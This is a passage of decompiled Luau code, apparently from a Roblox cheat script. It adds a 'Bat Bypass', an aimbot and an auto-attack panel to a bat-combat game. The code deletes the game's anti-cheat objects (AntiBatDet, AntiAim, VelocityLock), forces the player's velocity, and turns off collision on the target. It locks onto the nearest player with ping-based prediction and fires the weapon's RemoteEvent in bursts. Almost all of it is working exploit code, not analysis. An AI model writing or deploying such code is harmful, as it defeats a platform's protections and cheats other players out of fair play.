            if w5 then
                w5:Destroy()
            end
            pcall(function() -- [fn_2_341_5]
                w2.AssemblyLinearVelocity = Vector3.new(0, -0.1, 0)
                w2.AssemblyAngularVelocity = Vector3.zero
            end)
        end
    end
    local v107 = function() -- [fn_2_342]
        if v84.on then
            return
        end
        for w4, w5 in ipairs(v83) do
            local w6 = v46[w5]
            if not ((w6 and w6.get) and w6.get()) then
                continue
            end
            pcall(w6.set, false)
        end
        v84.on = true
        v84.runMode = "V2"
        local w1 = v73.Character
        if w1 then
            v102.start(w1)
        end
        v87 = v73.CharacterAdded:Connect(function(c1) -- [fn_2_342_1]
            task.wait(0.5)
            if v84.on and (v84.runMode == "V2") then
                v102.start(c1)
            end
        end)
    end
    local v108 = function() -- [fn_2_343]
        if not v84.on then
            return
        end
        v84.on = false
        if v87 then
            v87:Disconnect()
            v87 = nil
        end
        v102.stop()
    end
    local v109, v110 = "_KSKBP_AngV", "_KSKBP_Att"
    local v111 = {"LockBAV", "LockAngVel", "LockBodyAtt", "BatLock", "LockBAVAtt", "AutoBatAtt", "AutoBatAV", "AntiBatDet", "AntiAim", "VelocityLock"}
    local v112 = 15
    local v113 = 9
    local v114 = 3.5
    local v115 = 12
    local v116 = 1.15
    local v117 = 6
    local v118 = 0.04
    local v119 = 0.08
    local v120 = 0
    local v121 = {speed = 60, equipped = false, target = nil, intended = Vector3.zero, angV = nil, att = nil, hbConn = nil, safeConn = nil, respawnConn = nil, lastSwing = 0, swinging = false, noColConn = nil, noCol = {}}
    local v122 = function(b1) -- [fn_2_344]
        if not b1 then
            return
        end
        pcall(function() -- [fn_2_344_1]
            for x4, x5 in ipairs(v111) do
                local x6 = b1:FindFirstChild(x5)
                if not (x6) then
                    continue
                end
                x6:Destroy()
            end
            for x4, x5 in ipairs(b1:GetChildren()) do
                if not ((x5.Name ~= v109) and (x5.Name ~= v110)) then
                    continue
                end
                local x6 = x5.Name:lower()
                if (((x6:find("lockb") or x6:find("lockangv")) or x6:find("batlock")) or x6:find("antiaim")) or x6:find("velocitylock") then
                    x5:Destroy()
                end
            end
        end)
    end
    local v123 = function(b1) -- [fn_2_345]
        pcall(function() -- [fn_2_345_1]
            local x1 = b1:FindFirstChild(v109)
            if x1 then
                x1:Destroy()
            end
            local x2 = b1:FindFirstChild(v110)
            if x2 then
                x2:Destroy()
            end
        end)
        local w2 = Instance.new("Attachment")
        w2.Name = v110
        w2.Parent = b1
        local w3 = Instance.new("AngularVelocity")
        w3.Name = v109
        w3.Attachment0 = w2
        w3.RelativeTo = Enum.ActuatorRelativeTo.World
        w3.MaxTorque = math.huge
        w3.AngularVelocity = Vector3.zero
        w3.Parent = b1
        local w4 = v121
        local w5 = "att"
        local w6 = v121
        local w7 = "angV"
        local w8, w9 = w2, w3
        w4[w5] = w8
        w6[w7] = w9
    end
    local v124 = function() -- [fn_2_346]
        pcall(function() -- [fn_2_346_1]
            if v121.angV and v121.angV.Parent then
                v121.angV:Destroy()
            end
        end)
        pcall(function() -- [fn_2_346_2]
            if v121.att and v121.att.Parent then
                v121.att:Destroy()
            end
        end)
        local w1 = v121
        local w2 = "angV"
        local w3 = v121
        local w4 = "att"
        local w5, w6 = nil, nil
        w1[w2] = w5
        w3[w4] = w6
    end
    local v125 = function(b1) -- [fn_2_347]
        if (not b1) or (not b1:IsA("Tool")) then
            return false
        end
        local w2 = b1.Name:lower()
        return (w2:find("bat", 1, true) ~= nil) or (w2:find("slap", 1, true) ~= nil)
    end
    local v126 = function() -- [fn_2_348]
        local w1 = v73.Character
        if not w1 then
            return nil
        end
        for w5, w6 in ipairs(w1:GetChildren()) do
            if not (v125(w6)) then
                continue
            end
            return w6
        end
        local w2 = v73:FindFirstChildOfClass("Backpack")
        if w2 then
            for w6, w7 in ipairs(w2:GetChildren()) do
                if not (v125(w7)) then
                    continue
                end
                return w7
            end
        end
        return nil
    end
    local v127 = function(b1) -- [fn_2_349]
        local w2, w3 = nil, math.huge
        for w7, w8 in ipairs(v1:GetPlayers()) do
            if not ((w8 ~= v73) and w8.Character) then
                continue
            end
            local w9 = w8.Character:FindFirstChild("HumanoidRootPart")
            local w10 = w8.Character:FindFirstChildOfClass("Humanoid")
            if (w9 and w10) and (w10.Health > 0) then
                local w11 = (w9.Position - b1.Position).Magnitude
                if w11 < w3 then
                    w3 = w11
                    w2 = w9
                end
            end
        end
        return w2, w3
    end
    local v128 = function() -- [fn_2_350]
        local w1 = tick()
        if (w1 - v120) < 1 then
            return
        end
        v120 = w1
        local w2, w3 = pcall(function() -- [fn_2_350_1]
            return game:GetService("Stats").Network.ServerStatsItem["Data Ping"]:GetValue()
        end)
        if w2 and (type(w3) == "number") then
            v119 = math.clamp(w3 / 1000, 0.03, 0.3)
        end
    end
    local v129 = function(b1, b2, b3) -- [fn_2_351]
        local w4 = tick()
        if v121.swinging or ((w4 - v121.lastSwing) < v118) then
            return
        end
        local w5 = b1:FindFirstChildOfClass("Tool")
        if not v125(w5) then
            w5 = v126()
        end
        if not w5 then
            return
        end
        if w5.Parent ~= b1 then
            pcall(function() -- [fn_2_351_1]
                b2:EquipTool(w5)
            end)
        end
        v121.swinging = true
        v121.lastSwing = w4
        task.spawn(function() -- [fn_2_351_2]
            local x1 = function() -- [fn_2_351_2_1]
                pcall(function() -- [fn_2_351_2_1_1]
                    w5:Activate()
                    local z1 = w5:FindFirstChildWhichIsA("RemoteEvent")
                    if z1 then
                        z1:FireServer()
                    end
                end)
            end
            local x2
            local x3
            local x4
            local x5
            for x2 = 1, v117 do
                x1()
            end
            task.wait(0.02)
            local x2 = v121.target
            if ((x2 and x2.Parent) and b3.Parent) and ((x2.Position - b3.Position).Magnitude <= v112) then
                local x3
                local x4
                local x5
                local x6
                for x3 = 1, v117 do
                    x1()
                end
            end
            v121.swinging = false
        end)
    end
    local v130 = function() -- [fn_2_352]
        if v85 then
            v85:Disconnect()
            v85 = nil
        end
        if v86 then
            v86:Disconnect()
            v86 = nil
        end
        if v87 then
            v87:Disconnect()
            v87 = nil
        end
        pcall(function() -- [fn_2_352_1]
            if v102.stop then
                v102.stop()
            end
        end)
        v93()
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if w2 then
            pcall(function() -- [fn_2_352_2]
                local x1 = w2:FindFirstChild(v74)
                if x1 then
                    x1:Destroy()
                end
                local x2 = w2:FindFirstChild(v75)
                if x2 then
                    x2:Destroy()
                end
            end)
        end
    end
    local v131 = function() -- [fn_2_353]
        if v84.on then
            return
        end
        for w4, w5 in ipairs(v83) do
            local w6 = v46[w5]
            if not ((w6 and w6.get) and w6.get()) then
                continue
            end
            pcall(w6.set, false)
        end
        v130()
        v84.on = true
        v84.runMode = "V3"
        v121.equipped = false
        v121.target = nil
        v121.intended = Vector3.zero
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if w2 then
            v122(w2)
            v123(w2)
        end
        v121.hbConn = v72.Heartbeat:Connect(function() -- [fn_2_353_1]
            if (not v84.on) or (v84.runMode ~= "V3") then
                return
            end
            if v96() then
                v97()
                v88(false)
                return
            end
            local x1 = v73.Character
            local x2 = x1 and x1:FindFirstChildOfClass("Humanoid")
            local x3 = x1 and x1:FindFirstChild("HumanoidRootPart")
            if ((not x3) or (not x2)) or (x2.Health <= 0) then
                return
            end
            v122(x3)
            if (not v121.angV) or (not v121.angV.Parent) then
                v123(x3)
            end
            local x4 = x1:FindFirstChildOfClass("Tool")
            if not v125(x4) then
                local x5 = v126()
                if x5 then
                    pcall(function() -- [fn_2_353_1_1]
                        x2:EquipTool(x5)
                    end)
                end
            end
            v121.equipped = true
            local x4, x5 = v127(x3)
            if not x4 then
                v121.target = nil
                x2.AutoRotate = true
                if v121.angV then
                    v121.angV.AngularVelocity = Vector3.zero
                end
                return
            end
            v121.target = x4
            v128()
            local x6 = x4.AssemblyLinearVelocity
            local x7 = math.clamp(v119 + 0.1, 0.08, 0.32)
            local x8 = x4.Position + (Vector3.new(x6.X, 0, x6.Z) * x7)
            local x9 = nil
            if x5 <= v113 then
                x9 = x8
            else
                x9 = x8 + (x4.CFrame.LookVector * (((x6.Magnitude < 0.1) and 1.5) or 5))
            end
            local x10 = x9 - x3.Position
            local x11 = Vector3.new(x10.X, 0, x10.Z)
            x2.AutoRotate = false
            if (x10.Magnitude > 0.01) and (x11.Magnitude > 0.01) then
                local x12 = x3.Orientation.Y
                local x13 = (((math.deg(math.atan2(-x11.X, -x11.Z)) - x12) + 180) % 360) - 180
                local x14 = x3.Orientation.X
                local x15 = (((math.deg(math.atan2(x10.Y, x11.Magnitude)) - x14) + 180) % 360) - 180
                local x16 = math.clamp(math.rad(x13) * 40, -28, 28)
                local x17 = math.clamp(math.rad(x15) * 40, -28, 28)
                local x18 = math.rad(x3.Orientation.Y)
                local x19 = Vector3.new(math.cos(x18), 0, -math.sin(x18))
                v121.angV.AngularVelocity = Vector3.new(0, x16, 0) + (x19 * x17)
            else
                v121.angV.AngularVelocity = Vector3.zero
            end
            local x12 = tonumber(v121.speed) or 58
            if ((x12 ~= x12) or (x12 <= 0)) or (x12 == math.huge) then
                x12 = 58
            end
            local x13 = Vector3.new(x6.X, 0, x6.Z)
            local x14 = x11.Magnitude
            local x15 = nil
            if x14 > v114 then
                local x16 = math.min(x12, (x14 - v114) * v115)
                x15 = (x11.Unit * x16) + x13
            else
                x15 = x13
            end
            local x16 = x12 * v116
            if x15.Magnitude > x16 then
                x15 = x15.Unit * x16
            end
            local x17 = nil
            if math.abs(x10.Y) > 0.8 then
                x17 = math.clamp(x10.Y * 8, -40, 40)
            else
                x17 = -2
            end
            v121.intended = Vector3.new(x15.X, x17, x15.Z)
            x3.AssemblyLinearVelocity = v121.intended
            pcall(function() -- [fn_2_353_1_2]
                x3.Velocity = v121.intended
            end)
            if x14 > (v114 + 0.5) then
                pcall(function() -- [fn_2_353_1_3]
                    x2:Move(x11.Unit, false)
                end)
            else
                pcall(function() -- [fn_2_353_1_4]
                    x2:Move(Vector3.zero, false)
                end)
            end
            if x5 <= v112 then
                v129(x1, x2, x3)
            end
        end)
        v121.noColConn = v72.Stepped:Connect(function() -- [fn_2_353_2]
            if (not v84.on) or (v84.runMode ~= "V3") then
                return
            end
            local x1 = v121.target
            local x2 = x1 and x1.Parent
            if not x2 then
                return
            end
            for x6, x7 in ipairs(x2:GetDescendants()) do
                if not (x7:IsA("BasePart") and x7.CanCollide) then
                    continue
                end
                x7.CanCollide = false
                v121.noCol[x7] = true
            end
        end)
        v121.safeConn = v72.RenderStepped:Connect(function() -- [fn_2_353_3]
            if (not v84.on) or (v84.runMode ~= "V3") then
                return
            end
            local x1 = v73.Character
            local x2 = x1 and x1:FindFirstChild("HumanoidRootPart")
            if not x2 then
                return
            end
            local x3 = x2.AssemblyLinearVelocity
            if (math.abs(x3.X) > 350) or (math.abs(x3.Z) > 350) then
                x2.AssemblyLinearVelocity = v121.intended
            end
            v122(x2)
        end)
        if not v121.respawnConn then
            v121.respawnConn = v73.CharacterAdded:Connect(function(c1) -- [fn_2_353_4]
                task.wait(0.5)
                v121.equipped = false
                v121.target = nil
                if v84.on and (v84.runMode == "V3") then
                    local x2 = c1:WaitForChild("HumanoidRootPart", 5)
                    if x2 then
                        v122(x2)
                        v123(x2)
                    end
                end
            end)
        end
    end
    local v132 = function() -- [fn_2_354]
        if not v84.on then
            return
        end
        v84.on = false
        if v121.hbConn then
            v121.hbConn:Disconnect()
            v121.hbConn = nil
        end
        if v121.safeConn then
            v121.safeConn:Disconnect()
            v121.safeConn = nil
        end
        if v121.noColConn then
            v121.noColConn:Disconnect()
            v121.noColConn = nil
        end
        for w4 in pairs(v121.noCol) do
            if not (w4 and w4.Parent) then
                continue
            end
            pcall(function() -- [fn_2_354_1]
                w4.CanCollide = true
            end)
        end
        v121.noCol = {}
        if v121.respawnConn then
            v121.respawnConn:Disconnect()
            v121.respawnConn = nil
        end
        v121.equipped = false
        v121.target = nil
        v121.swinging = false
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        local w3 = w1 and w1:FindFirstChildOfClass("Humanoid")
        if w2 then
            pcall(function() -- [fn_2_354_2]
                w2.AssemblyLinearVelocity = w2.AssemblyLinearVelocity * 0.3
            end)
        end
        if w3 then
            w3.AutoRotate = true
        end
        if v121.angV then
            pcall(function() -- [fn_2_354_3]
                v121.angV.AngularVelocity = Vector3.zero
            end)
        end
        v124()
        if w2 then
            local w4 = w2:FindFirstChild(v109)
            if w4 then
                w4:Destroy()
            end
            local w5 = w2:FindFirstChild(v110)
            if w5 then
                w5:Destroy()
            end
        end
    end
    local v133 = function() -- [fn_2_355]
        if v84.on then
            return
        end
        if v84.mode == "V2" then
            v107()
        elseif v84.mode == "V3" then
            v131()
        else
            v84.runMode = "V1"
            v106()
        end
    end
    v97 = function() -- [fn_2_356]
        if not v84.on then
            return
        end
        if v84.runMode == "V2" then
            v108()
        elseif v84.runMode == "V3" then
            v132()
        else
            v98()
        end
    end
    local v134 = Instance.new("Frame")
    v134.Name = "BatBypassPanel"
    v134.Size = UDim2.new(1, 0, 0, 124)
    v134.BackgroundColor3 = v6
    v134.BorderSizePixel = 0
    v134.LayoutOrder = 4
    v134.Parent = v45
    local v135 = Instance.new("UICorner", v134)
    v135.CornerRadius = UDim.new(0, 10)
    local v136 = Instance.new("UIStroke", v134)
    v136.Color = v8
    v136.Thickness = 1.5
    local v137 = Instance.new("TextLabel")
    v137.BackgroundTransparency = 1
    v137.Position = UDim2.new(0, 8, 0, 4)
    v137.Size = UDim2.new(0, 100, 0, 16)
    v137.Text = "ATTACK"
    v137.Font = Enum.Font.GothamBold
    v137.TextSize = 11
    v137.TextColor3 = v12
    v137.TextXAlignment = Enum.TextXAlignment.Left
    v137.Parent = v134
    v52(v134, UDim2.new(0, 8, 0, 26), "Bat Bypass", UDim2.new(0, 100, 0, 18))
    local v138, v139 = v51(v134, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_357]
        if b1 then
            v133()
        else
            v97()
        end
    end)
    v88 = v139
    v52(v134, UDim2.new(0, 8, 0, 58), "Mode", UDim2.new(0, 60, 0, 18))
    local v140 = v53(v134, UDim2.new(1, -100, 0, 58), UDim2.new(0, 26, 0, 18), "V1", true)
    local v141 = v53(v134, UDim2.new(1, -72, 0, 58), UDim2.new(0, 26, 0, 18), "V2", false)
    local v142 = v53(v134, UDim2.new(1, -44, 0, 58), UDim2.new(0, 26, 0, 18), "V3", false)
    local v143 = function(b1, b2, b3) -- [fn_2_358]
        local w4 = Instance.new("TextBox")
        w4.Name = b1
        w4.Size = UDim2.new(0, 36, 0, 22)
        w4.Position = UDim2.new(1, -44, 0, b2)
        w4.BackgroundColor3 = v5
        w4.Text = tostring(b3)
        w4.Font = Enum.Font.GothamBold
        w4.TextSize = 12
        w4.TextColor3 = v10
        w4.TextXAlignment = Enum.TextXAlignment.Center
        w4.ClearTextOnFocus = false
        w4.Parent = v134
        local w5 = Instance.new("UICorner", w4)
        w5.CornerRadius = UDim.new(0, 6)
        local w6 = Instance.new("UIStroke", w4)
        w6.Color = v8
        w6.Thickness = 1.5
        w4:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_358_1]
            local x1 = w4.Text:gsub("%D", "")
            if w4.Text ~= x1 then
                w4.Text = x1
            end
        end)
        return w4
    end
    local v144 = v52(v134, UDim2.new(0, 8, 0, 92), "Bypass Speed", UDim2.new(0, 100, 0, 18))
    local v145 = v143("BypassSpeed", 90, v84.speed)
    local v146 = function() -- [fn_2_359]
        local w1 = tonumber(v145.Text)
        if w1 and (w1 > 0) then
            v84.speed = math.clamp(math.floor(w1), 1, 250)
        end
        v145.Text = tostring(v84.speed)
    end
    v145.FocusLost:Connect(v146)
    v47.apply.BypassSpeed = v146
    local v147 = v52(v134, UDim2.new(0, 8, 0, 92), "V3 Speed", UDim2.new(0, 100, 0, 18))
    local v148 = v143("BypassV3Speed", 90, v121.speed)
    local v149 = function() -- [fn_2_360]
        local w1 = tonumber(v148.Text)
        if w1 and (w1 > 0) then
            v121.speed = math.clamp(math.floor(w1), 1, 250)
        end
        v148.Text = tostring(v121.speed)
    end
    v148.FocusLost:Connect(v149)
    v47.apply.BypassV3Speed = v149
    local v150 = v52(v134, UDim2.new(0, 8, 0, 92), "Aimbot Speed", UDim2.new(0, 100, 0, 18))
    local v151 = v143("AimbotSpeed", 90, v101.speed)
    local v152 = function() -- [fn_2_361]
        local w1 = tonumber(v151.Text)
        if w1 and (w1 > 0) then
            v101.speed = math.clamp(math.floor(w1), 1, 120)
        end
        v151.Text = tostring(v101.speed)
    end
    v151.FocusLost:Connect(v152)
    v47.apply.AimbotSpeed = v152
    local v153 = function(b1, b2) -- [fn_2_362]
        b1.BackgroundColor3 = (b2 and v9) or v5
        b1.TextColor3 = (b2 and v10) or v11
        local w3 = b1:FindFirstChildOfClass("UIStroke")
        if w3 then
            w3.Color = (b2 and v8) or v7
        end
    end
    local v154 = function() -- [fn_2_363]
        v153(v140, v84.mode == "V1")
        v153(v141, v84.mode == "V2")
        v153(v142, v84.mode == "V3")
        v144.Visible = v84.mode == "V1"
        v145.Visible = v84.mode == "V1"
        v150.Visible = v84.mode == "V2"
        v151.Visible = v84.mode == "V2"
        v147.Visible = v84.mode == "V3"
        v148.Visible = v84.mode == "V3"
    end
    local v155 = function(b1) -- [fn_2_364]
        if ((b1 ~= "V1") and (b1 ~= "V2")) and (b1 ~= "V3") then
            return
        end
        if v84.mode ~= b1 then
            local w2 = v84.on
            if w2 then
                v97()
            end
            v84.mode = b1
            if w2 then
                v133()
            end
        end
        v154()
    end
    v140.MouseButton1Click:Connect(function() -- [fn_2_365]
        v155("V1")
    end)
    v141.MouseButton1Click:Connect(function() -- [fn_2_366]
        v155("V2")
    end)
    v142.MouseButton1Click:Connect(function() -- [fn_2_367]
        v155("V3")
    end)
    v154()
    v47.bypassMode = {get = function() -- [fn_2_368]
        return v84.mode
    end, set = function(b1) -- [fn_2_369]
        v155(b1)
    end}
    v46.BatBypass = {get = function() -- [fn_2_370]
        return v84.on
    end, set = function(b1) -- [fn_2_371]
        v139(b1 == true)
        if b1 then
            v133()
        else
            v97()
        end
    end}
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = false
    local v75 = function() -- [fn_2_372]
    
    end
    local v76 = {"AutoLeft", "AutoRight", "AutoBat", "BatV2", "LockEnemy", "BatBypass"}
    local v77 = {enabled = false, conn = nil, speed = 55, cfg = {FOLLOW_SPEED = 55, ACTIVATE_DISTANCE = 16, MIN_FOLLOW_DISTANCE = 1, ACTIVATION_GAP = 0.12, SWING_BURST = 6, SNAP_IN = true, SNAP_MIN = 5, SNAP_MAX = 4, PREDICTION_TIME = 0.22, PREDICT_AHEAD = 3, MAX_VELOCITY_CHANGE = 150, VELOCITY_SMOOTHING = 0.2, MAX_HORIZONTAL_VELOCITY = 80, SERVER_TICKRATE = 1 / 60, MIN_PING_COMPENSATION = 0.03, MAX_PING_COMPENSATION = 0.25, ACCELERATION_PREDICTION_WEIGHT = 0.3, DIRECTION_CHANGE_DETECTION_TIME = 0.12, QUICK_DIRECTION_CHANGE_MULTIPLIER = 1.5, GRAVITY = 196.2, AIR_CONTROL_FACTOR = 0.8, MIN_AIRBORNE_TIME = 0.08, SWING_COOLDOWN = 0.05}, st = {targetPlayer = nil, lastTargetPos = nil, targetVelocity = Vector3.zero, smoothedVelocity = Vector3.zero, velocityHistory = {}, accelerationHistory = {}, aerialVelocityHistory = {}, verticalVelocityHistory = {}, previousDirection = nil, lastDirectionChangeTime = 0, airborneTime = 0, lastYVelocity = 0, lastActivationTime = 0, currentPing = 0.1, realPingMs = 0, previousAutoRotate = nil, previousHumanoid = nil, swingLocked = false, nextSwingAt = 0}}
    v77.avg = function(b1) -- [fn_2_373]
        if (#b1) == 0 then
            return Vector3.zero
        end
        local w2 = Vector3.zero
        for w6, w7 in ipairs(b1) do
            w2 = w2 + w7
        end
        return w2 / (#b1)
    end
    v77.push = function(b1, b2, b3) -- [fn_2_374]
        table.insert(b1, b2)
        if (#b1) > b3 then
            table.remove(b1, 1)
        end
    end
    v77.reset = function() -- [fn_2_375]
        local w1 = v77.st
        w1.targetPlayer = nil
        w1.lastTargetPos = nil
        w1.targetVelocity = Vector3.zero
        w1.smoothedVelocity = Vector3.zero
        w1.velocityHistory = {}
        w1.accelerationHistory = {}
        w1.aerialVelocityHistory = {}
        w1.verticalVelocityHistory = {}
        w1.previousDirection = nil
        w1.airborneTime = 0
        w1.lastYVelocity = 0
    end
    v77.findBat = function() -- [fn_2_376]
        local w1 = v73.Character
        if not w1 then
            return nil
        end
        local w2 = w1:FindFirstChildOfClass("Tool")
        if w2 then
            local w3 = w2.Name:lower()
            if w3:find("bat") or w3:find("slap") then
                return w2
            end
        end
        local w3 = v73:FindFirstChildOfClass("Backpack")
        if w3 then
            for w7, w8 in ipairs(w3:GetChildren()) do
                if not (w8:IsA("Tool")) then
                    continue
                end
                local w9 = w8.Name:lower()
                if w9:find("bat") or w9:find("slap") then
                    return w8
                end
            end
        end
        return nil
    end
    v77.nearest = function(b1) -- [fn_2_377]
        local w2, w3 = nil, math.huge
        for w7, w8 in ipairs(v1:GetPlayers()) do
            if not ((w8 ~= v73) and w8.Character) then
                continue
            end
            local w9 = w8.Character:FindFirstChild("HumanoidRootPart")
            local w10 = w8.Character:FindFirstChildOfClass("Humanoid")
            if (w9 and w10) and (w10.Health > 0) then
                local w11 = (w9.Position - b1.Position).Magnitude
                if w11 < w3 then
                    w3 = w11
                    w2 = w8
                end
            end
        end
        return w2, w3
    end
    v77.face = function(b1, b2) -- [fn_2_378]
        if b2.Magnitude < 0.01 then
            return
        end
        local w3 = b1.CFrame.LookVector:Cross(b2.Unit)
        local w4 = math.asin(math.clamp(w3.Magnitude, -1, 1))
        b1.AssemblyAngularVelocity = ((w3.Magnitude > 0.01) and ((w3.Unit * w4) * 80)) or Vector3.zero
    end
    v77.updatePing = function() -- [fn_2_379]
        local w1, w2 = pcall(function() -- [fn_2_379_1]
            return game:GetService("Stats").Network.ServerStatsItem["Data Ping"]:GetValue()
        end)
        if w1 and (type(w2) == "number") then
            v77.st.realPingMs = math.floor(w2)
        end
        v77.st.currentPing = math.clamp(v77.st.realPingMs / 1000, v77.cfg.MIN_PING_COMPENSATION, v77.cfg.MAX_PING_COMPENSATION)
    end
    v77.swing = function(b1, b2) -- [fn_2_380]
        local w3, w4 = v77.st, v77.cfg
        local w5 = tick()
        if w3.swingLocked or (w5 < w3.nextSwingAt) then
            return false
        end
        local w6 = v73.Character
        if not w6 then
            return false
        end
        local w7 = v77.findBat()
        if not w7 then
            return false
        end
        w3.swingLocked = true
        w3.nextSwingAt = w5 + w4.SWING_COOLDOWN
        pcall(function() -- [fn_2_380_1]
            if w7.Parent ~= w6 then
                local x1 = w6:FindFirstChildOfClass("Humanoid")
                if x1 then
                    x1:EquipTool(w7)
                end
            end
            if b1 and b2 then
                local x1 = Vector3.new(b2.X - b1.Position.X, 0, b2.Z - b1.Position.Z)
                if x1.Magnitude > 0.05 then
                    b1.CFrame = CFrame.lookAt(b1.Position, b1.Position + x1)
                    if w4.SNAP_IN and (x1.Magnitude > w4.SNAP_MIN) then
                        local x2 = math.clamp(x1.Magnitude - w4.SNAP_MIN, 0, w4.SNAP_MAX)
                        b1.CFrame = b1.CFrame + ((x1.Unit * x2) * 0.6)
                    end
                end
            end
        end)
        local w8 = w7:FindFirstChildWhichIsA("RemoteEvent")
        local w9 = function(c1) -- [fn_2_380_2]
            local x2
            local x3
            local x4
            local x5
            for x2 = 1, c1 do
                pcall(function() -- [fn_2_380_2_1]
                    w7:Activate()
                end)
                if not (w8) then
                    continue
                end
                pcall(function() -- [fn_2_380_2_2]
                    w8:FireServer()
                end)
            end
        end
        w9(w4.SWING_BURST)
        task.spawn(function() -- [fn_2_380_3]
            task.wait(0.02)
            if w7.Parent == w6 then
                w9(math.max(w4.SWING_BURST - 2, 2))
            end
        end)
        task.delay(w4.SWING_COOLDOWN, function() -- [fn_2_380_4]
            w3.swingLocked = false
        end)
        return true
    end
    v77.loop = function(b1) -- [fn_2_381]
        local w2, w3 = v77.st, v77.cfg
        local w4 = tonumber(v77.speed) or 55
        if ((w4 ~= w4) or (w4 <= 0)) or (w4 == math.huge) then
            w4 = 55
        end
        w3.FOLLOW_SPEED = w4
        if not v77.enabled then
            return
        end
        local w5 = v73.Character
        if not w5 then
            return
        end
        local w6 = w5:FindFirstChild("HumanoidRootPart")
        local w7 = w5:FindFirstChildOfClass("Humanoid")
        if ((not w6) or (not w7)) or (w7.Health <= 0) then
            return
        end
        w7.AutoRotate = false
        if not w5:FindFirstChildOfClass("Tool") then
            local w8 = v77.findBat()
            if w8 and (w8.Parent ~= w5) then
                pcall(function() -- [fn_2_381_1]
                    w7:EquipTool(w8)
                end)
            end
        end
        local w8 = v77.nearest(w6)
        if (not w8) or (not w8.Character) then
            v77.reset()
            return
        end
        local w9 = w8.Character:FindFirstChild("HumanoidRootPart")
        local w10 = w8.Character:FindFirstChildOfClass("Humanoid")
        if ((not w9) or (not w10)) or (w10.Health <= 0) then
            v77.reset()
            return
        end
        if w2.targetPlayer ~= w8 then
            v77.reset()
        end
        w2.targetPlayer = w8
        v77.updatePing()
        local w11 = w9.Position
        local w12 = math.max(b1, 1 / 240)
        if w2.lastTargetPos then
            local w13 = (w11 - w2.lastTargetPos) / w12
            local w14 = w13 - w2.targetVelocity
            if w14.Magnitude > w3.MAX_VELOCITY_CHANGE then
                w13 = w2.targetVelocity + (w14.Unit * w3.MAX_VELOCITY_CHANGE)
            end
            local w15 = Vector3.new(w13.X, 0, w13.Z)
            if w15.Magnitude > w3.MAX_HORIZONTAL_VELOCITY then
                w15 = w15.Unit * w3.MAX_HORIZONTAL_VELOCITY
                w13 = Vector3.new(w15.X, w13.Y, w15.Z)
            end
            v77.push(w2.accelerationHistory, (w13 - w2.targetVelocity) / w12, 4)
            v77.push(w2.velocityHistory, w13, 8)
            v77.push(w2.verticalVelocityHistory, w13.Y, 5)
            w2.targetVelocity = w13
            w2.smoothedVelocity = w2.smoothedVelocity:Lerp(w13, w3.VELOCITY_SMOOTHING)
        end
        w2.lastTargetPos = w11
        local w13 = w10.FloorMaterial == Enum.Material.Air
        w2.airborneTime = (w13 and (w2.airborneTime + w12)) or 0
        if w13 and (w2.airborneTime >= w3.MIN_AIRBORNE_TIME) then
            v77.push(w2.aerialVelocityHistory, w2.targetVelocity, 6)
        elseif not w13 then
            w2.aerialVelocityHistory = {}
        end
        local w14 = w2.smoothedVelocity
        if w13 and ((#w2.aerialVelocityHistory) > 0) then
            local w15 = v77.avg(w2.aerialVelocityHistory)
            w14 = Vector3.new(w15.X, w2.targetVelocity.Y, w15.Z) * w3.AIR_CONTROL_FACTOR
        end
        local w15 = false
        local w16 = Vector3.new(w2.targetVelocity.X, 0, w2.targetVelocity.Z)
        if w16.Magnitude > 5 then
            local w17 = w16.Unit
            if w2.previousDirection and (w2.previousDirection:Dot(w17) < 0.5) then
                w15 = (tick() - w2.lastDirectionChangeTime) < w3.DIRECTION_CHANGE_DETECTION_TIME
                w2.lastDirectionChangeTime = tick()
            end
            w2.previousDirection = w17
        end
        local w17 = w2.currentPing + w3.SERVER_TICKRATE
        local w18 = (w15 and (w17 * w3.QUICK_DIRECTION_CHANGE_MULTIPLIER)) or w17
        local w19 = v77.avg(w2.accelerationHistory)
        local w20 = (w19 * w3.ACCELERATION_PREDICTION_WEIGHT) * ((w18 * w18) * 0.5)
        local w21 = (w11 + (w14 * w18)) + w20
        local w22 = w3.PREDICTION_TIME * 1.1
        if w13 then
            w21 = (w21 + (w14 * w22)) + Vector3.new(0, (((-0.5) * w3.GRAVITY) * w22) * w22, 0)
        else
            w21 = w21 + (w14 * w22)
        end
        local w23 = Vector3.new(w14.X, 0, w14.Z)
        if w23.Magnitude > 1 then
            w21 = w21 + (w23.Unit * w3.PREDICT_AHEAD)
        end
        local w24 = w11 + (Vector3.new(w14.X, 0, w14.Z) * w18)
        local w25 = (w11 - w6.Position).Magnitude
        if w25 <= (w3.ACTIVATE_DISTANCE + 4) then
            w21 = w24
        end
        local w26 = w21 - w6.Position
        v77.face(w6, w26)
        if math.min(w25, (w24 - w6.Position).Magnitude) <= w3.ACTIVATE_DISTANCE then
            if (tick() - w2.lastActivationTime) >= w3.ACTIVATION_GAP then
                if v77.swing(w6, w24) then
                    w2.lastActivationTime = tick()
                end
            end
        end
        if w26.Magnitude > w3.MIN_FOLLOW_DISTANCE then
            w6.AssemblyLinearVelocity = w26.Unit * w3.FOLLOW_SPEED
        else
            local w27 = w6.AssemblyLinearVelocity
            w6.AssemblyLinearVelocity = Vector3.new(0, w27.Y * 0.5, 0)
        end
    end
    v77.start = function() -- [fn_2_382]
        if v77.enabled then
            return
        end
        v77.enabled = true
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChildOfClass("Humanoid")
        if w2 then
            v77.st.previousHumanoid = w2
            v77.st.previousAutoRotate = w2.AutoRotate
            w2.AutoRotate = false
        end
        v77.reset()
        v77.st.lastActivationTime = 0
        v77.conn = v72.RenderStepped:Connect(function(c1) -- [fn_2_382_1]
            pcall(v77.loop, c1)
        end)
    end
    v77.stop = function() -- [fn_2_383]
        if not v77.enabled then
            return
        end
        v77.enabled = false
        if v77.conn then
            v77.conn:Disconnect()
            v77.conn = nil
        end
        local w1 = v73.Character
        if w1 then
            local w2 = w1:FindFirstChild("HumanoidRootPart")
            local w3 = w1:FindFirstChildOfClass("Humanoid")
            if w2 then
                w2.AssemblyLinearVelocity = Vector3.zero
                w2.AssemblyAngularVelocity = Vector3.zero
            end
